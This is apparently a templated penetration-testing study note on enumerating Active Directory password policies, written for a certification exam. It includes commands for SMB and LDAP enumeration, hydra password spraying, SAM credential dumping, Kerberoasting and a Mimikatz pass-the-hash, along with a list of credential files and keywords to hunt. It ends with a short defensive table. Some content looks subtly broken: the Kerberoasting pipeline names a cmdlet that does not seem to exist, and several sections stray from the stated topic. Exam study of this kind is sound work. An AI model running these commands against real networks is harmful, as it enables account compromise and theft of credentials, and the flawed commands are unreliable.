```markdown
---
tags:
  - cpts
  - penetration-testing
  - "password-policy-enumeration"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Enumerating & Retrieving Password Policies

> **🎯 Objective:** Understand and enumerate Active Directory password policies to inform credential attack strategies.

---

## 📋 Overview

Password policy enumeration is a critical reconnaissance step in Active Directory assessments. Understanding the domain's password requirements, lockout thresholds, and complexity rules helps determine the feasibility of password spraying attacks and guides credential attack strategies.

**Key Concepts:**
- Password Spraying Planning
- Lockout Avoidance
- Attack Vector Selection
- Risk Assessment

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 445,139,135,137,49152-65535 TARGET_IP
```

### Service-Specific Enumeration
```bash
enum4linux -P TARGET_IP
rpcclient -U "" -N TARGET_IP
crackmapexec smb TARGET_IP --pass-pol
ldapsearch -h TARGET_IP -x -b "DC=DOMAIN,DC=LOCAL" -s sub "*"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak password policies (short length, low complexity) | Increased risk of brute force attacks | High |
| Low lockout thresholds | Higher chance of account lockouts during attacks | Medium |
| No password history enforcement | Easier to reuse previous passwords | Medium |

### Misconfiguration Checklist
- [ ] Weak minimum password length
- [ ] Inadequate lockout threshold
- [ ] Absence of password complexity requirements
- [ ] Lack of password history enforcement

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Password Spraying
```bash
hydra -L users.txt -P passwords.txt smb://TARGET_IP login
```

### Attack Vector 2: Credential Dumping
```bash
crackmapexec smb TARGET_IP -u avazquez -p Password123 --sam
```

### Attack Vector 3: Kerberoasting
```powershell
Import-Module .\PowerView.ps1
Get-DomainUser | Get-DomainTSPkg | Invoke-Kerberoast
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
crackmapexec smb TARGET_IP -u avazquez -p Password123 --privs
```

### Persistence & Lateral Movement
```powershell
Invoke-Mimikatz -Command '"sekurlsa::pth /user:avazquez /domain:INLANEFREIGHT.LOCAL /ntlm:HASH /runas"'
```

---

## 🗺️ Exam Mental Model

```text
Password Policy Enumeration -> Discovery & Enumeration (SMB, LDAP) -> Vulnerability Identification (Weak Policies) -> Exploitation (Spraying, Dumping, Kerberoasting) -> Post-Exploitation (Privilege Escalation, Persistence)
```

> [!SUCCESS] Password Policy Rule of Thumb
> Always check for weak password policies before launching credential attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Password Spraying | Monitor failed logon attempts (Event ID 4625) | Implement strong lockout thresholds and monitor anomalies |
| Credential Dumping | Detect unusual SMB traffic patterns | Harden local security policies, use LAPS for password management |
| Kerberoasting | Identify unauthorized TGS requests | Enable account protection features, limit service principal names |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use multiple tools and methods to enumerate password policies.
> 2. Weak policies increase the risk of successful brute force attacks.
> 3. Monitor for anomalies in authentication logs to detect credential abuse.

---

## 🔗 Related Topics

- [[password-spraying]]
- [[credential-dumping]]
- [[kerberoasting]]

---

## 🧪 Practice

- [ ] HTB Room: Password Policy Lab
- [ ] CTF Challenge: Enumerate and Exploit Weak Policies
- [ ] Reproduce exploit manually without tools
```